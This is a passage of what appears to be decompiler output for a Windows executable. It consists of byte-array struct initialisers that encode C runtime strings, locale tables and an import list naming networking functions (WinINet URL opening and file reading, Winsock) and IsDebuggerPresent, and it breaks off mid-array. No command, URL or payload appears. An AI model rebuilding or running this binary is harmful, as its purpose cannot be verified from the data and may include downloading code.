  {77, 0, 105, 0, 99, 0, 114, 0, 111, 0, 115, 0, 111, 0, 102, 0, 116, 0, 32, 0, 86, 0, 105, 0, 115, 0, 117, 0, 97, 0, 108, 0, 32, 0, 67, 0, 43, 
  0, 43, 0, 32, 0, 82, 0, 117, 0, 110, 0, 116, 0, 105, 0, 109, 0, 101, 0, 32, 0, 76, 0, 105, 0, 98, 0, 114, 0, 97, 0, 114, 0, 121},
  {10, 0, 10},
  {46, 0, 46, 0, 46},
  {60, 0, 112, 0, 114, 0, 111, 0, 103, 0, 114, 0, 97, 0, 109, 0, 32, 0, 110, 0, 97, 0, 109, 0, 101, 0, 32, 0, 117, 0, 110, 0, 107, 0, 110, 0, 
  111, 0, 119, 0, 110, 0, 62},
  {82, 0, 117, 0, 110, 0, 116, 0, 105, 0, 109, 0, 101, 0, 32, 0, 69, 0, 114, 0, 114, 0, 111, 0, 114, 0, 33, 0, 10, 0, 10, 0, 80, 0, 114, 0, 111, 
  0, 103, 0, 114, 0, 97, 0, 109, 0, 58, 0, 32, 0, 0, 0, 92, 0, 0, 0, 80, 65, 84, 72, 0, 0, 0, 0, 46, 99, 111, 109, 0, 0, 0, 0, 46, 101, 120, 
  101, 0, 0, 0, 0, 46, 98, 97, 116, 0, 0, 0, 0, 46, 99, 109, 100, 0, 0, 0, 0, 46, 92},
};
struct data_40ed1c data_40ed1c = {
  {(void *)sub_406d30, (void *)sub_406c85},
  "Unknown exception",
  {(void *)&byte_4103bc},
  {(void *)sub_406d8c},
  {99, 115, 109, 224, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 3, 0, 0, 0, 32, 5, 147, 25},
  {5, 0, 0, 192, 11, 0, 0, 0, 0, 0, 0, 0, 29, 0, 0, 192, 4, 0, 0, 0, 0, 0, 0, 0, 150, 0, 0, 192, 4, 0, 0, 0, 0, 0, 0, 0, 141, 0, 0, 192, 8, 0, 
  0, 0, 0, 0, 0, 0, 142, 0, 0, 192, 8, 0, 0, 0, 0, 0, 0, 0, 143, 0, 0, 192, 8, 0, 0, 0, 0, 0, 0, 0, 144, 0, 0, 192, 8, 0, 0, 0, 0, 0, 0, 0, 
  145, 0, 0, 192, 8, 0, 0, 0, 0, 0, 0, 0, 146, 0, 0, 192, 8, 0, 0, 0, 0, 0, 0, 0, 147, 0, 0, 192, 8, 0, 0, 0, 0, 0, 0, 0, 180, 2, 0, 192, 8, 0, 
  0, 0, 0, 0, 0, 0, 181, 2, 0, 192, 8, 0, 0, 0, 0, 0, 0, 0, 3, 0, 0, 0, 9, 0, 0, 0, 144, 0, 0, 0, 12},
  {75, 0, 69, 0, 82, 0, 78, 0, 69, 0, 76, 0, 51, 0, 50, 0, 46, 0, 68, 0, 76, 0, 76, 0, 0, 0, 0, 0, 70, 108, 115, 70, 114, 101, 101, 0, 70, 108, 
  115, 83, 101, 116, 86, 97, 108, 117, 101, 0, 70, 108, 115, 71, 101, 116, 86, 97, 108, 117, 101, 0, 70, 108, 115, 65, 108, 108, 111, 99, 0, 0, 
  0, 0, 71, 101, 116, 80, 114, 111, 99, 101, 115, 115, 87, 105, 110, 100, 111, 119, 83, 116, 97, 116, 105, 111, 110, 0, 71, 101, 116, 85, 115, 
  101, 114, 79, 98, 106, 101, 99, 116, 73, 110, 102, 111, 114, 109, 97, 116, 105, 111, 110, 87, 0, 0, 0, 71, 101, 116, 76, 97, 115, 116, 65, 
  99, 116, 105, 118, 101, 80, 111, 112, 117, 112, 0, 0, 71, 101, 116, 65, 99, 116, 105, 118, 101, 87, 105, 110, 100, 111, 119, 0, 77, 101, 115, 
  115, 97, 103, 101, 66, 111, 120, 87, 0, 85, 0, 83, 0, 69, 0, 82, 0, 51, 0, 50, 0, 46, 0, 68, 0, 76, 0, 76, 0, 0, 0, 0, 0, 61, 0, 0, 0, 83, 
  121, 115, 116, 101, 109, 82, 111, 111, 116},
  {72, 0, 72, 0, 58, 0, 109, 0, 109, 0, 58, 0, 115, 0, 115},
  {100, 0, 100, 0, 100, 0, 100, 0, 44, 0, 32, 0, 77, 0, 77, 0, 77, 0, 77, 0, 32, 0, 100, 0, 100, 0, 44, 0, 32, 0, 121, 0, 121, 0, 121, 0, 121},
  {77, 0, 77, 0, 47, 0, 100, 0, 100, 0, 47, 0, 121, 0, 121},
  {80, 0, 77},
  {65, 0, 77},
  {68, 0, 101, 0, 99, 0, 101, 0, 109, 0, 98, 0, 101, 0, 114},
  {78, 0, 111, 0, 118, 0, 101, 0, 109, 0, 98, 0, 101, 0, 114},
  {79, 0, 99, 0, 116, 0, 111, 0, 98, 0, 101, 0, 114},
  {83, 0, 101, 0, 112, 0, 116, 0, 101, 0, 109, 0, 98, 0, 101, 0, 114},
  {65, 0, 117, 0, 103, 0, 117, 0, 115, 0, 116},
  {74, 0, 117, 0, 108, 0, 121},
  {74, 0, 117, 0, 110, 0, 101},
  {65, 0, 112, 0, 114, 0, 105, 0, 108},
  {77, 0, 97, 0, 114, 0, 99, 0, 104},
  {70, 0, 101, 0, 98, 0, 114, 0, 117, 0, 97, 0, 114, 0, 121},
  {74, 0, 97, 0, 110, 0, 117, 0, 97, 0, 114, 0, 121},
  {68, 0, 101, 0, 99},
  {78, 0, 111, 0, 118},
  {79, 0, 99, 0, 116},
  {83, 0, 101, 0, 112},
  {65, 0, 117, 0, 103},
  {74, 0, 117, 0, 108},
  {74, 0, 117, 0, 110},
  {77, 0, 97, 0, 121},
  {65, 0, 112, 0, 114},
  {77, 0, 97, 0, 114},
  {70, 0, 101, 0, 98},
  {74, 0, 97, 0, 110},
  {83, 0, 97, 0, 116, 0, 117, 0, 114, 0, 100, 0, 97, 0, 121},
  {70, 0, 114, 0, 105, 0, 100, 0, 97, 0, 121},
  {84, 0, 104, 0, 117, 0, 114, 0, 115, 0, 100, 0, 97, 0, 121},
  {87, 0, 101, 0, 100, 0, 110, 0, 101, 0, 115, 0, 100, 0, 97, 0, 121},
  {84, 0, 117, 0, 101, 0, 115, 0, 100, 0, 97, 0, 121},
  {77, 0, 111, 0, 110, 0, 100, 0, 97, 0, 121},
  {83, 0, 117, 0, 110, 0, 100, 0, 97, 0, 121},
  {83, 0, 97, 0, 116},
  {70, 0, 114, 0, 105},
  {84, 0, 104, 0, 117},
  {87, 0, 101, 0, 100},
  {84, 0, 117, 0, 101},
  {77, 0, 111, 0, 110},
  {83, 0, 117, 0, 110, 0, 0, 0, 72, 72, 58, 109, 109, 58, 115, 115, 0, 0, 0, 0, 100, 100, 100, 100, 44, 32, 77, 77, 77, 77, 32, 100, 100, 44, 
  32, 121, 121, 121, 121, 0, 77, 77, 47, 100, 100, 47, 121, 121, 0, 0, 0, 0, 80, 77, 0, 0, 65, 77, 0, 0, 68, 101, 99, 101, 109, 98, 101, 114, 
  0, 0, 0, 0, 78, 111, 118, 101, 109, 98, 101, 114, 0, 0, 0, 0, 79, 99, 116, 111, 98, 101, 114, 0, 83, 101, 112, 116, 101, 109, 98, 101, 114, 
  0, 0, 0, 65, 117, 103, 117, 115, 116},
};
struct data_40f388 data_40f388 = {
  {32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 40, 0, 40, 0, 40, 0, 40, 0, 40, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 
  32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 72, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 
  16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 132, 0, 132, 0, 132, 0, 132, 0, 132, 0, 132, 0, 132, 0, 132, 0, 132, 0, 132, 0, 16, 
  0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 129, 0, 129, 0, 129, 0, 129, 0, 129, 0, 129, 0, 1, 0, 1, 0, 1, 0, 1, 0, 1, 0, 1, 0, 1, 0, 1, 0, 
  1, 0, 1, 0, 1, 0, 1, 0, 1, 0, 1, 0, 1, 0, 1, 0, 1, 0, 1, 0, 1, 0, 1, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 130, 0, 130, 0, 130, 0, 
  130, 0, 130, 0, 130, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2, 
  0, 16, 0, 16, 0, 16, 0, 16, 0, 32, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 
  0, 32, 0, 32, 0, 32, 0, 32, 0, 104, 0, 40, 0, 40, 0, 40, 0, 40, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 
  0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 72, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 
  0, 16, 0, 16, 0, 16, 0, 132, 0, 132, 0, 132, 0, 132, 0, 132, 0, 132, 0, 132, 0, 132, 0, 132, 0, 132, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 
  16, 0, 16, 0, 129, 1, 129, 1, 129, 1, 129, 1, 129, 1, 129, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 
  1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 130, 1, 130, 1, 130, 1, 130, 1, 130, 1, 130, 1, 2, 1, 2, 
  1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 16, 0, 16, 0, 16, 0, 16, 0, 
  32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 
  32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 72, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 
  16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 20, 0, 20, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 20, 0, 16, 0, 
  16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 
  1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 16, 0, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 
  2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 16, 0, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 1, 
  1, 0, 0, 0, 0, 128, 129, 130, 131, 132, 133, 134, 135, 136, 137, 138, 139, 140, 141, 142, 143, 144, 145, 146, 147, 148, 149, 150, 151, 152, 
  153, 154, 155, 156, 157, 158, 159, 160, 161, 162, 163, 164, 165, 166, 167, 168, 169, 170, 171, 172, 173, 174, 175, 176, 177, 178, 179, 180, 
  181, 182, 183, 184, 185, 186, 187, 188, 189, 190, 191, 192, 193, 194, 195, 196, 197, 198, 199, 200, 201, 202, 203, 204, 205, 206, 207, 208, 
  209, 210, 211, 212, 213, 214, 215, 216, 217, 218, 219, 220, 221, 222, 223, 224, 225, 226, 227, 228, 229, 230, 231, 232, 233, 234, 235, 236, 
  237, 238, 239, 240, 241, 242, 243, 244, 245, 246, 247, 248, 249, 250, 251, 252, 253, 254, 255},
  {0, 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16, 17, 18, 19, 20, 21, 22, 23, 24, 25, 26, 27, 28, 29, 30, 31, 32, 33, 34, 35, 36, 37, 
  38, 39, 40, 41, 42, 43, 44, 45, 46, 47, 48, 49, 50, 51, 52, 53, 54, 55, 56, 57, 58, 59, 60, 61, 62, 63, 64, 97, 98, 99, 100, 101, 102, 103, 
  104, 105, 106, 107, 108, 109, 110, 111, 112, 113, 114, 115, 116, 117, 118, 119, 120, 121, 122, 91, 92, 93, 94, 95, 96, 97, 98, 99, 100, 101, 
  102, 103, 104, 105, 106, 107, 108, 109, 110, 111, 112, 113, 114, 115, 116, 117, 118, 119, 120, 121, 122, 123, 124, 125, 126, 127, 128, 129, 
  130, 131, 132, 133, 134, 135, 136, 137, 138, 139, 140, 141, 142, 143, 144, 145, 146, 147, 148, 149, 150, 151, 152, 153, 154, 155, 156, 157, 
  158, 159, 160, 161, 162, 163, 164, 165, 166, 167, 168, 169, 170, 171, 172, 173, 174, 175, 176, 177, 178, 179, 180, 181, 182, 183, 184, 185, 
  186, 187, 188, 189, 190, 191, 192, 193, 194, 195, 196, 197, 198, 199, 200, 201, 202, 203, 204, 205, 206, 207, 208, 209, 210, 211, 212, 213, 
  214, 215, 216, 217, 218, 219, 220, 221, 222, 223, 224, 225, 226, 227, 228, 229, 230, 231, 232, 233, 234, 235, 236, 237, 238, 239, 240, 241, 
  242, 243, 244, 245, 246, 247, 248, 249, 250, 251, 252, 253, 254, 255, 128, 129, 130, 131, 132, 133, 134, 135, 136, 137, 138, 139, 140, 141, 
  142, 143, 144, 145, 146, 147, 148, 149, 150, 151, 152, 153, 154, 155, 156, 157, 158, 159, 160, 161, 162, 163, 164, 165, 166, 167, 168, 169, 
  170, 171, 172, 173, 174, 175, 176, 177, 178, 179, 180, 181, 182, 183, 184, 185, 186, 187, 188, 189, 190, 191, 192, 193, 194, 195, 196, 197, 
  198, 199, 200, 201, 202, 203, 204, 205, 206, 207, 208, 209, 210, 211, 212, 213, 214, 215, 216, 217, 218, 219, 220, 221, 222, 223, 224, 225, 
  226, 227, 228, 229, 230, 231, 232, 233, 234, 235, 236, 237, 238, 239, 240, 241, 242, 243, 244, 245, 246, 247, 248, 249, 250, 251, 252, 253, 
  254, 255},
  {0, 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16, 17, 18, 19, 20, 21, 22, 23, 24, 25, 26, 27, 28, 29, 30, 31, 32, 33, 34, 35, 36, 37, 
  38, 39, 40, 41, 42, 43, 44, 45, 46, 47, 48, 49, 50, 51, 52, 53, 54, 55, 56, 57, 58, 59, 60, 61, 62, 63, 64, 65, 66, 67, 68, 69, 70, 71, 72, 
  73, 74, 75, 76, 77, 78, 79, 80, 81, 82, 83, 84, 85, 86, 87, 88, 89, 90, 91, 92, 93, 94, 95, 96, 65, 66, 67, 68, 69, 70, 71, 72, 73, 74, 75, 
  76, 77, 78, 79, 80, 81, 82, 83, 84, 85, 86, 87, 88, 89, 90, 123, 124, 125, 126, 127, 128, 129, 130, 131, 132, 133, 134, 135, 136, 137, 138, 
  139, 140, 141, 142, 143, 144, 145, 146, 147, 148, 149, 150, 151, 152, 153, 154, 155, 156, 157, 158, 159, 160, 161, 162, 163, 164, 165, 166, 
  167, 168, 169, 170, 171, 172, 173, 174, 175, 176, 177, 178, 179, 180, 181, 182, 183, 184, 185, 186, 187, 188, 189, 190, 191, 192, 193, 194, 
  195, 196, 197, 198, 199, 200, 201, 202, 203, 204, 205, 206, 207, 208, 209, 210, 211, 212, 213, 214, 215, 216, 217, 218, 219, 220, 221, 222, 
  223, 224, 225, 226, 227, 228, 229, 230, 231, 232, 233, 234, 235, 236, 237, 238, 239, 240, 241, 242, 243, 244, 245, 246, 247, 248, 249, 250, 
  251, 252, 253, 254, 255},
  {67, 0, 79, 0, 78, 0, 79, 0, 85, 0, 84, 0, 36},
};
struct data_4103bc data_4103bc = {
  {0},
  {(void *)&off_412510, (void *)&byte_4103d0},
  {0, 0, 0, 0, 0, 0, 0, 0, 1},
  {(void *)&off_4103e0},
  {(char *)&off_4103e0 + 8},
  {0},
  {(void *)&off_412510},
  {0, 0, 0, 0, 0, 0, 0, 0, 255, 255, 255, 255, 0, 0, 0, 0, 64},
  {(void *)&byte_4103d0},
};
__declspec(align(16)) struct data_410420 data_410420 = {
  {0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 212, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_401fe8},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 212, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_4020c3},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 212, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_4022b6},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 212, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_402645},
  {0},
  {(void *)sub_4026a1},
  {0},
  {(char *)&byte_4104ac + 16},
  {2},
  {(char *)&byte_4104ac + 28, (char *)&byte_4104ac + 56},
  {0},
  {(void *)&off_412000},
  {0, 0, 0, 0, 255, 255, 255, 255, 0, 0, 0, 0, 12},
  {(void *)sub_4026d3},
  {0},
  {(void *)&off_41201c},
  {0, 0, 0, 0, 255, 255, 255, 255, 0, 0, 0, 0, 12},
  {(void *)sub_406d57},
  {254, 255, 255, 255, 0, 0, 0, 0, 204, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_4028bc, (void *)sub_4028d0},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 192, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_402c78},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 212, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_40392d},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 208, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_404e4d},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 208, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_4058dc},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 204, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_405a8e},
  {0},
  {(void *)sub_405a5a},
  {254, 255, 255, 255, 0, 0, 0, 0, 180, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_40607f},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 216, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_406528},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 212, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_406569},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 208, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_406bbe},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 212, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_406eca},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 216, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_407845},
  {254, 255, 255, 255},
  {(void *)sub_407854},
  {254, 255, 255, 255, 0, 0, 0, 0, 216, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_407a07},
  {254, 255, 255, 255},
  {(void *)sub_407a13},
  {254, 255, 255, 255, 0, 0, 0, 0, 212, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_407dae},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 216, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_407e0a, (void *)sub_407e0e},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 192, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_407ff7},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 216, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_40819b, (void *)sub_4081ae},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 208, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_4091e2},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 212, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_4094fc},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 204, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_4098ce},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 212, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_409c52},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 204, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_40a67a},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 204, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_40acfc},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 212, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_40b0fc},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 200, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_40b2c1},
  {0},
  {(void *)sub_40b1fd},
  {254, 255, 255, 255, 0, 0, 0, 0, 208, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_40b398},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 212, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_40b795},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 208, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_401229, (void *)sub_40122f},
  {52, 10, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 68, 10, 1, 0, 72, 225, 0, 0, 32, 10, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 158, 10, 1, 0, 52, 225, 0, 0, 236, 
  8, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 2, 11, 1, 0, 0, 224, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 154, 13, 1, 0, 48, 
  16, 1, 0, 36, 16, 1, 0, 18, 16, 1, 0, 2, 16, 1, 0, 240, 15, 1, 0, 170, 10, 1, 0, 184, 10, 1, 0, 206, 10, 1, 0, 222, 10, 1, 0, 238, 10, 1, 0, 
  16, 11, 1, 0, 28, 11, 1, 0, 54, 11, 1, 0, 72, 11, 1, 0, 94, 11, 1, 0, 114, 11, 1, 0, 134, 11, 1, 0, 162, 11, 1, 0, 192, 11, 1, 0, 210, 11, 1, 
  0, 230, 11, 1, 0, 246, 11, 1, 0, 2, 12, 1, 0, 18, 12, 1, 0, 40, 12, 1, 0, 54, 12, 1, 0, 70, 12, 1, 0, 82, 12, 1, 0, 104, 12, 1, 0, 128, 12, 
  1, 0, 152, 12, 1, 0, 192, 12, 1, 0, 204, 12, 1, 0, 226, 12, 1, 0, 242, 12, 1, 0, 4, 13, 1, 0, 30, 13, 1, 0, 44, 13, 1, 0, 62, 13, 1, 0, 84, 
  13, 1, 0, 110, 13, 1, 0, 136, 13, 1, 0, 168, 13, 1, 0, 186, 13, 1, 0, 210, 13, 1, 0, 222, 13, 1, 0, 236, 13, 1, 0, 250, 13, 1, 0, 4, 14, 1, 
  0, 28, 14, 1, 0, 50, 14, 1, 0, 74, 14, 1, 0, 100, 14, 1, 0, 116, 14, 1, 0, 138, 14, 1, 0, 154, 14, 1, 0, 162, 14, 1, 0, 184, 14, 1, 0, 206, 
  14, 1, 0, 224, 14, 1, 0, 236, 14, 1, 0, 246, 14, 1, 0, 2, 15, 1, 0, 20, 15, 1, 0, 34, 15, 1, 0, 52, 15, 1, 0, 68, 15, 1, 0, 90, 15, 1, 0, 
  106, 15, 1, 0, 126, 15, 1, 0, 154, 15, 1, 0, 166, 15, 1, 0, 180, 15, 1, 0, 198, 15, 1, 0, 224, 15, 1, 0, 0, 0, 0, 0, 136, 10, 1, 0, 116, 10, 
  1, 0, 96, 10, 1, 0, 80, 10, 1, 0, 0, 0, 0, 0, 12, 0, 0, 128, 115, 0, 0, 128, 52, 0, 0, 128, 0, 0, 0, 0, 87, 83, 50, 95, 51, 50, 46, 100, 108, 
  108, 0, 0, 154, 0, 73, 110, 116, 101, 114, 110, 101, 116, 79, 112, 101, 110, 87, 0, 153, 0, 73, 110, 116, 101, 114, 110, 101, 116, 79, 112, 
  101, 110, 85, 114, 108, 87, 0, 0, 159, 0, 73, 110, 116, 101, 114, 110, 101, 116, 82, 101, 97, 100, 70, 105, 108, 101, 0, 0, 107, 0, 73, 110, 
  116, 101, 114, 110, 101, 116, 67, 108, 111, 115, 101, 72, 97, 110, 100, 108, 101, 0, 87, 73, 78, 73, 78, 69, 84, 46, 100, 108, 108, 0, 25, 1, 
  69, 120, 105, 116, 80, 114, 111, 99, 101, 115, 115, 0, 138, 3, 79, 117, 116, 112, 117, 116, 68, 101, 98, 117, 103, 83, 116, 114, 105, 110, 
  103, 87, 0, 0, 2, 2, 71, 101, 116, 76, 97, 115, 116, 69, 114, 114, 111, 114, 0, 0, 115, 4, 83, 101, 116, 76, 97, 115, 116, 69, 114, 114, 111, 
  114, 0, 0, 0, 3, 73, 115, 68, 101, 98, 117, 103, 103, 101, 114, 80, 114, 101, 115, 101, 110, 116, 0, 75, 69, 82, 78, 69, 76, 51, 50, 46, 100, 
  108, 108, 0, 0, 203, 2, 72, 101, 97, 112, 65, 108, 108, 111, 99, 0, 121, 2, 71, 101, 116, 83, 121, 115, 116, 101, 109, 84, 105, 109, 101, 65, 
  115, 70, 105, 108, 101, 84, 105, 109, 101, 0, 134, 1, 71, 101, 116, 67, 111, 109, 109, 97, 110, 100, 76, 105, 110, 101, 65, 0, 211, 2, 72, 
  101, 97, 112, 83, 101, 116, 73, 110, 102, 111, 114, 109, 97, 116, 105, 111, 110, 0, 0, 192, 4, 84, 101, 114, 109, 105, 110, 97, 116, 101, 80, 
  114, 111, 99, 101, 115, 115, 0, 0, 192, 1, 71, 101, 116, 67, 117, 114, 114, 101, 110, 116, 80, 114, 111, 99, 101, 115, 115, 0, 211, 4, 85, 
  110, 104, 97, 110, 100, 108, 101, 100, 69, 120, 99, 101, 112, 116, 105, 111, 110, 70, 105, 108, 116, 101, 114, 0, 0, 165, 4, 83, 101, 116, 
  85, 110, 104, 97, 110, 100, 108, 101, 100, 69, 120, 99, 101, 112, 116, 105, 111, 110, 70, 105, 108, 116, 101, 114, 0, 69, 2, 71, 101, 116, 
